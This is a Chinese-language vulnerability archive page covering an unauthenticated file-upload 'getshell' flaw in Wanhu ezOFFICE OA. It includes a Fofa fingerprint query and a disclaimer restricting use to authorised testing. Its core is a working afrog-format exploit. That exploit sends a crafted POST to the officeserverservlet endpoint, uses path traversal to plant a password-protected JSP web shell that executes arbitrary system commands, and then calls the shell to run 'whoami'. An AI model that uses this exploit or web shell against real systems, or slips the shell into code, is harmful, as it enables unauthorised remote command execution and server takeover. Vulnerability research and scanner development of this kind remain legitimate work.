---
title: 'wanhu-oa-officeserverservlet-upload-file: 万户 OA 前台无条件 GETSHELL'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: wanhu-oa-officeserverservlet-upload-file
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-officeserverservlet-upload-file.yaml
biupoc_url: https://poc.biu.life/ti/VvF2Vz5bvINF4DmV4JUwESV3elIID42OCRy5rJbazp0A8l_PGwsOEuJsGlJEwx5GmUGjLjSS3ZvYL1ENm1YIUIlTZIToqWfng6AJ1IStrpT34gik5CE-Vcvt9ZYqVC7-NWcM
references:
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload
- https://github.com/CrackerCat/vulnerability-lab
- https://bbs.decoyit.com/thread-199-1-1.html
- https://cn-sec.com/archives/1635461.html
- https://buaq.net/go-155255.html
- https://cloud.tencent.com/developer/article/2479747
- https://github.com/gmh5225/CVE-2022-HW-POC
- https://blog.csdn.net/HBohan/article/details/121162962
- https://cn-sec.com/archives/1613650.html
- https://buaq.net/go-122226.html
---

# wanhu-oa-officeserverservlet-upload-file: 万户 OA 前台无条件 GETSHELL

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VvF2Vz5bvINF4DmV4JUwESV3elIID42OCRy5rJbazp0A8l_PGwsOEuJsGlJEwx5GmUGjLjSS3ZvYL1ENm1YIUIlTZIToqWfng6AJ1IStrpT34gik5CE-Vcvt9ZYqVC7-NWcM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wanhu-oa-officeserverservlet-upload-file
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

141是控制从什么地方读取，300是控制读取内容的长度app="万户网络-ezOFFICE" && port="7001"

## PoC

```yaml
id: wanhu-oa-officeserverservlet-upload-file

info:
  name: 万户 OA 前台无条件 GETSHELL
  author: d4m1ts
  severity: critical
  verified: true
  description: |
    141是控制从什么地方读取，300是控制读取内容的长度
    app="万户网络-ezOFFICE" && port="7001"
  reference:
    - https://rce.ink/index/view/318.go

set:
  hostname: request.url.host
rules:
  r0:
    request:
      raw: |
        POST /defaultroot/officeserverservlet HTTP/1.1
        Host: {{hostname}}
        Content-Type: application/x-www-form-urlencoded

        DBSTEP V3.0     141             0               300             DBSTEP=REJTVEVQ
        OPTION=U0FWRUZJTEU=
        RECORDID=
        isDoc=dHJ1ZQ==
        moduleType=Z292ZG9jdW1lbnQ=
        FILETYPE={{base64("../../upload/html/osias.jsp")}}
        ABCCBANNNNN<% if("osias".equals(request.getParameter("pwd"))){ java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("i")).getInputStream(); int a = -1; byte[] b = new byte[2048]; out.print("<pre>"); while((a=in.read(b))!=-1){ out.println(new String(b)); } out.print("</pre>"); } %>
    expression: true
  r1:
    request:
      method: GET
      path: /defaultroot/upload/html/osias.jsp?pwd=osias&i=whoami
    expression: response.status == 200 && response.body.bcontains(b'ABCCBANNNNN') && response.body.bcontains(b'<pre>')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_wanhu-oa-officeserverservlet-upload-file-万户-oa-前台无条件-getshell.yaml`](../../pocs/2025/2025_wanhu-oa-officeserverservlet-upload-file-万户-oa-前台无条件-getshell.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-officeserverservlet-upload-file.yaml
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload
- https://github.com/CrackerCat/vulnerability-lab
- https://bbs.decoyit.com/thread-199-1-1.html
- https://cn-sec.com/archives/1635461.html
- https://buaq.net/go-155255.html
- https://cloud.tencent.com/developer/article/2479747
- https://github.com/gmh5225/CVE-2022-HW-POC
- https://blog.csdn.net/HBohan/article/details/121162962
- https://cn-sec.com/archives/1613650.html
- https://buaq.net/go-122226.html
